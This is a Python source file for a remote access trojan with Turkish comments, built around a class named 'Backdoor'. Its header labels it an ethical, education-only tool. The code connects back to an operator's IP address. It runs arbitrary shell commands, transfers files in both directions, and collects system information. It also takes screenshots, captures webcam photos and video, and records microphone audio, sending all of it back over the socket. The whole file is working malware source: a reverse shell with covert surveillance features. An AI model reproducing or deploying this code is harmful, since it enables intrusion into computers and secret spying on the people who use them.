#!/usr/bin/env python3
"""
🔒 ETHICAL REMOTE ACCESS TOOL - SERVER
SADECE EĞİTİM AMAÇLIDIR - KENDİ SİSTEMİNDE KULLAN
"""

import socket
import subprocess
import os
import platform
import base64
import json
import tempfile
import threading
from io import BytesIO

# Linux/Kali için gerekli kütüphaneler
try:
    import cv2
    import sounddevice as sd
    import soundfile as sf
    import pyautogui
    HAS_ADVANCED = True
except ImportError:
    HAS_ADVANCED = False

class Backdoor:
    def __init__(self, ip, port):
        self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.connection.connect((ip, port))
        print(f"[+] {ip}:{port} bağlandı")

    def execute_command(self, command):
        try:
            result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
            output = result.stdout + result.stderr
            return output if output else "Komut çalıştı ama çıktı yok"
        except Exception as e:
            return f"Hata: {str(e)}"

    def change_directory(self, path):
        try:
            os.chdir(path)
            return f"Dizin değiştirildi: {os.getcwd()}"
        except Exception as e:
            return f"Dizin hatası: {str(e)}"

    def read_file(self, file_path):
        try:
            with open(file_path, "rb") as file:
                return base64.b64encode(file.read()).decode()
        except Exception as e:
            return f"Dosya okuma hatası: {str(e)}"

    def write_file(self, file_path, content):
        try:
            with open(file_path, "wb") as file:
                file.write(base64.b64decode(content))
            return "Dosya başarıyla yazıldı"
        except Exception as e:
            return f"Dosya yazma hatası: {str(e)}"

    def get_system_info(self):
        try:
            info = {
                "system": platform.system(),
                "hostname": socket.gethostname(),
                "username": os.getenv('USER'),
                "current_dir": os.getcwd(),
                "python_version": platform.python_version(),
                "distribution": self.get_linux_distro()
            }
            return json.dumps(info, indent=2)
        except Exception as e:
            return f"Sistem bilgisi hatası: {str(e)}"

    def get_linux_distro(self):
        try:
            with open('/etc/os-release', 'r') as f:
                lines = f.readlines()
                for line in lines:
                    if line.startswith('PRETTY_NAME='):
                        return line.split('=')[1].strip().strip('"')
            return "Unknown Linux"
        except:
            return "Linux"

    def get_screenshot(self):
        """Linux ekran görüntüsü alma"""
        if not HAS_ADVANCED:
            return "Gerekli kütüphaneler yüklü değil: pip3 install pyautogui"
        
        try:
            # Linux'ta ekran görüntüsü
            screenshot = pyautogui.screenshot()
            img_buffer = BytesIO()
            screenshot.save(img_buffer, format='PNG')
            img_buffer.seek(0)
            return base64.b64encode(img_buffer.getvalue()).decode()
        except Exception as e:
            # Alternatif yöntem
            try:
                result = subprocess.run(["import", "-window", "root", "png:-"], 
                                      capture_output=True, shell=False)
                if result.returncode == 0:
                    return base64.b64encode(result.stdout).decode()
                else:
                    return f"Ekran görüntüsü alınamadı: {result.stderr}"
            except Exception as e2:
                return f"Ekran görüntüsü hatası: {str(e)} - {str(e2)}"

    def get_camera_image(self):
        """Linux kamerasından görüntü alma"""
        if not HAS_ADVANCED:
            return "Gerekli kütüphaneler yüklü değil: pip3 install opencv-python"
        
        try:
            cap = cv2.VideoCapture(0)
            if not cap.isOpened():
                return "Kamera açılamadı"
            
            # Kamera ayarları
            cap.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
            cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
            
            ret, frame = cap.read()
            cap.release()
            
            if not ret:
                return "Görüntü alınamadı"
            
            # Görüntüyü base64'e çevir
            success, buffer = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 80])
            if not success:
                return "Görüntü işlenemedi"
            
            return base64.b64encode(buffer).decode()
        except Exception as e:
            return f"Kamera hatası: {str(e)}"

    def record_audio(self, duration=10):
        """Linux mikrofondan ses kaydı alma"""
        if not HAS_ADVANCED:
            return "Gerekli kütüphaneler yüklü değil: pip3 install sounddevice soundfile"
        
        try:
            # Ses kaydı ayarları
            sample_rate = 44100
            channels = 2
            
            print(f"[+] {duration} saniye ses kaydı başlıyor...")
            recording = sd.rec(
                int(duration * sample_rate),
                samplerate=sample_rate,
                channels=channels,
                dtype='float64'
            )
            sd.wait()  # Kayıt bitene kadar bekle
            
            # Geçici dosyaya kaydet
            with tempfile.NamedTemporaryFile(suffix='.wav', delete=False) as temp_file:
                sf.write(temp_file.name, recording, sample_rate)
                temp_file.flush()
                
                # Dosyayı oku ve base64'e çevir
                with open(temp_file.name, 'rb') as f:
                    audio_data = f.read()
                
                # Geçici dosyayı sil
                os.unlink(temp_file.name)
                
            return base64.b64encode(audio_data).decode()
        except Exception as e:
            return f"Ses kaydı hatası: {str(e)}"

    def get_webcam_stream(self, duration=5):
        """Webcam'den video kaydı (kısa süreli)"""
        if not HAS_ADVANCED:
            return "Gerekli kütüphaneler yüklü değil"
        
        try:
            cap = cv2.VideoCapture(0)
            if not cap.isOpened():
                return "Kamera açılamadı"
            
            frames = []
            start_time = cv2.getTickCount()
            
            while True:
                ret, frame = cap.read()
                if not ret:
                    break
                
                frames.append(frame)
                
                # Süre kontrolü
                elapsed_time = (cv2.getTickCount() - start_time) / cv2.getTickFrequency()
                if elapsed_time >= duration:
                    break
            
            cap.release()
            
            if not frames:
                return "Video kaydı alınamadı"
            
            # Videoyu kaydet
            with tempfile.NamedTemporaryFile(suffix='.avi', delete=False) as temp_file:
                fourcc = cv2.VideoWriter_fourcc(*'XVID')
                out = cv2.VideoWriter(temp_file.name, fourcc, 20.0, (640, 480))
                
                for frame in frames:
                    out.write(frame)
                
                out.release()
                
                # Dosyayı oku
                with open(temp_file.name, 'rb') as f:
                    video_data = f.read()
                
                os.unlink(temp_file.name)
                
            return base64.b64encode(video_data).decode()
        except Exception as e:
            return f"Video kaydı hatası: {str(e)}"

    def send_data(self, data):
        try:
            json_data = json.dumps(data)
            self.connection.send(json_data.encode())
        except Exception as e:
            print(f"Gönderme hatası: {e}")

    def receive_data(self):
        try:
            json_data = ""
            while True:
                chunk = self.connection.recv(1024).decode()
                if not chunk:
                    break
                json_data += chunk
                try:
                    return json.loads(json_data)
                except json.JSONDecodeError:
                    continue
        except Exception as e:
            print(f"Alma hatası: {e}")
            return None

    def start(self):
        try:
            while True:
                # Komut al
                command_data = self.receive_data()
                if not command_data:
                    continue

                command = command_data.get("command", "")
                args = command_data.get("args", [])

                print(f"[+] Alınan komut: {command} {args}")

                if command == "exit":
                    self.send_data({"output": "Bağlantı kapatılıyor..."})
                    break
                elif command == "cd":
                    output = self.change_directory(args[0]) if args else "Kullanım: cd <dizin>"
                elif command == "download":
                    output = self.read_file(args[0]) if args else "Kullanım: download <dosya>"
                elif command == "upload":
                    output = self.write_file(args[0], args[1]) if len(args) >= 2 else "Kullanım: upload <dosya> <içerik>"
                elif command == "sysinfo":
                    output = self.get_system_info()
                elif command == "screenshot":
                    output = self.get_screenshot()
                elif command == "camera":
                    output = self.get_camera_image()
                elif command == "record_audio":
                    duration = int(args[0]) if args else 10
                    output = self.record_audio(duration)
                elif command == "webcam_video":
                    duration = int(args[0]) if args else 5
                    output = self.get_webcam_stream(duration)
                else:
                    # Normal komut
                    full_command = command + " " + " ".join(args) if args else command
                    output = self.execute_command(full_command)

                # Çıktıyı gönder
                self.send_data({"output": output})

        except Exception as e:
            print(f"[-] Hata: {e}")
        finally:
            self.connection.close()

if __name__ == "__main__":
    # KALİ'NİN IP'SİNİ YAZ
    backdoor = Backdoor("LOCAL_IP_ADDRESS", 8080)
    backdoor.start()
